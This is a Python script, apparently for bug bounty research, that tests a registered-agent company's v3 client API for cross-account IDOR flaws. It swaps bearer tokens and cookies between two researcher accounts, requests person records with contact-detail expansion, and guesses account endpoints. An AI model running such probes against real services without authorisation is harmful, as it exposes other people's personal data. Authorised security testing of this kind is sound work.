#!/usr/bin/env python3
"""SAQR: cross-account IDOR battery on ctapi3 (a@ vs b@ — researcher-owned).

GET-only. Uses freshly harvested tokens for BOTH researcher accounts.
Controls (own-object requests) establish the baseline; tests hit the OTHER
account's object IDs. No third-party/customer data touched.
"""
import json, sys, time
from pathlib import Path
import requests

HANDLE = "xxssrf"
BASE = "https://accounts.northwestregisteredagent.com"
TOKDIR = Path("/home/z/my-project/secrets/tokens")
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/idor-results.json")
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/142.0 Safari/537.36 SAQR-H1")

A_PERSON = "a7a96334-4ae3-42a0-96a1-c9345e6a11c5"
B_PERSON = "59332ca7-0a85-4021-8b49-ea16f7c4ac36"
A_ACCOUNT = "988787f6-edbe-42f1-9b3e-334dc502e37c"
B_ACCOUNT = "bca0f438-9503-4e66-a3ac-19455eb47f0b"


def load(label):
    p = TOKDIR / f"nwra-{label}-ctapi3-token.json"
    d = json.loads(p.read_text())
    return d["token"], d.get("cookie_header", "")


def req(S, path, token, cookies=""):
    r = S.get(BASE + path,
              headers={"X-HackerOne-Handle": HANDLE, "User-Agent": UA,
                       "Accept": "application/json", "Origin": BASE,
                       "Referer": f"{BASE}/",
                       "Authorization": f"Bearer {token}",
                       "Cookie": cookies},
              timeout=20, allow_redirects=False)
    return r


def main():
    a_tok, a_ck = load("a")
    b_tok, b_ck = load("b")
    S = requests.Session()
    S.trust_env = False
    tests = [
        ("CTRL-b-own-person", B_PERSON, b_tok, b_ck),
        ("CTRL-a-own-person", A_PERSON, a_tok, a_ck),
        ("IDOR-b-token->a-person", A_PERSON, b_tok, b_ck),
        ("IDOR-a-token->b-person", B_PERSON, a_tok, a_ck),
    ]
    results = []
    for name, pid, tok, ck in tests:
        r = req(S, f"/api/v3/client/person/{pid}", tok, ck)
        body = r.text or ""
        results.append({"test": name, "person": pid[:8], "status": r.status_code,
                        "len": len(body), "snippet": body[:220]})
        print(f"{name}: {r.status_code} len={len(body)} {body[:120]}")
        time.sleep(0.4)
    # include= expansion on cross access
    r = req(S, f"/api/v3/client/person/{A_PERSON}?include=person_emails,person_phones,person_addresses",
            b_tok, b_ck)
    results.append({"test": "IDOR-b-token->a-person-include", "status": r.status_code,
                    "len": len(r.text), "snippet": r.text[:400]})
    print(f"IDOR-include: {r.status_code} len={len(r.text)} {r.text[:200]}")
    # account-scoped endpoints with foreign account id in query/path guesses (GET-only)
    for p in [f"/api/v3/client/account/{A_ACCOUNT}/summary",
              f"/api/v3/client/accounts/{A_ACCOUNT}"]:
        r = req(S, p, b_tok, b_ck)
        results.append({"test": f"ACCT-SCAN {p}", "status": r.status_code,
                        "len": len(r.text), "snippet": r.text[:160]})
        print(f"{p[:60]}: {r.status_code} len={len(r.text)}")
        time.sleep(0.3)
    OUT.write_text(json.dumps({"captured": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                               "results": results}, indent=2))
    OUT.chmod(0o600)
    print(json.dumps({"saved": str(OUT)}))
    return 0


if __name__ == "__main__":
    sys.exit(main())
